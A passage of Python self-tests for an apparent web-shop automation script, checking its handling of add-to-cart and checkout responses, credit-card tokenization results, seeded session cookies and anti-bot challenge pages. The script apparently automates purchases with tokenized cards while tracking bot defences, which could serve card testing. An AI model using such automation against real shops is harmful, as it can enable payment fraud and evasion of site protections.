        assert not ok, msg
        assert "Product not purchasable" in msg, msg

    def t6():
        _reset({})
        s = FakeSession({})
        resp = FakeResponse(403, {"content-type": "text/html"},
                            body=b"<html>Forbidden</html>")
        buf = io.StringIO()
        with redirect_stdout(buf):
            _track_request(s, "GET", "http://x/checkout/", resp, time.time(),
                           operation_check=_check_checkout_get)
        out = buf.getvalue()
        assert "403" in out
        assert "HTTP Result: FAILED" in out
        assert "Operation Result: FAILED" in out

    def t7():
        resp = FakeResponse(200, {"content-type": "application/json"},
                            body=b'{"data": null}')
        body, err = _safe_json(resp)
        assert err is None
        assert body == {"data": None}
        data = body.get("data") if isinstance(body, dict) else None
        tcc = data.get("tokenizeCreditCard") if isinstance(data, dict) else None
        tok = tcc.get("token") if isinstance(tcc, dict) else None
        assert tok is None

        bad = FakeResponse(200, {"content-type": "application/json"},
                           body=b"<html>not json</html>")
        b2, e2 = _safe_json(bad)
        assert b2 is None and e2 is not None

    def t8():
        _reset({})
        buf = io.StringIO()
        with redirect_stdout(buf):
            _track_request(None, "POST", "http://x/", None, time.time(),
                           error="Connection timeout")
        out = buf.getvalue()
        assert "Connection timeout" in out
        assert "HTTP Result: FAILED" in out
        assert "EXTERNAL" in out

    def t9():
        real = FakeResponse(200, {"content-type": "text/html; charset=UTF-8"},
                            body=b"<html><body><button name='add_to_cart'>Buy</button></body></html>")
        ok, msg = _check_category_page(real)
        assert ok, msg

        ch = FakeResponse(200, {"content-type": "text/html"},
                          body=b"<html><title>Just a moment...</title>"
                               b"<div id='challenge-platform'></div></html>")
        ok2, msg2 = _check_category_page(ch)
        assert not ok2, msg2
        assert "challenge" in msg2.lower()

        nf = FakeResponse(403, {"content-type": "text/html"}, body=b"<html>no</html>")
        ok3, _ = _check_category_page(nf)
        assert not ok3

    def t10():
        r1 = FakeResponse(200, {"content-type": "application/json"},
                          body=b'{"error":{"message":"Product not purchasable"}}')
        ok1, m1 = _check_add_to_cart(r1)
        assert not ok1 and "Product not purchasable" in m1, m1

        r2 = FakeResponse(200, {"content-type": "application/json"},
                          body=b'{"error":"Cart is empty"}')
        ok2, m2 = _check_add_to_cart(r2)
        assert not ok2 and "Cart is empty" in m2, m2

        r3 = FakeResponse(200, {"content-type": "application/json"},
                          body=b'{"fragments":{},"cart_hash":"abc"}')
        ok3, _ = _check_add_to_cart(r3)
        assert ok3

        expected = {"a": "1", "b": "2"}
        s_ok = FakeSession({"a": "1", "b": "2"})
        held, miss = _verify_seeded_session(expected, s_ok)
        assert held == 2 and miss == []
        s_bad = FakeSession({"a": "1"})
        held2, miss2 = _verify_seeded_session(expected, s_bad)
        assert held2 == 1 and miss2 == ["b"]

    check("200 without Set-Cookie", t1)
    check("200 with new cookie", t2)
    check("cookie updated", t3)
    check("cookie removed", t4)
    check("add_to_cart application error", t5)
    check("checkout 403", t6)
    check("JSON with None / invalid JSON", t7)
    check("connection timeout", t8)
    check("category page real vs challenge", t9)
    check("add_to_cart error detail + session verify", t10)

    print(f"\nTests: {passed} passed, {failed} failed")
    return 0 if failed == 0 else 1


if __name__ == "__main__":
    if "--test" in sys.argv:
        sys.exit(_run_tests())
    sys.exit(main())
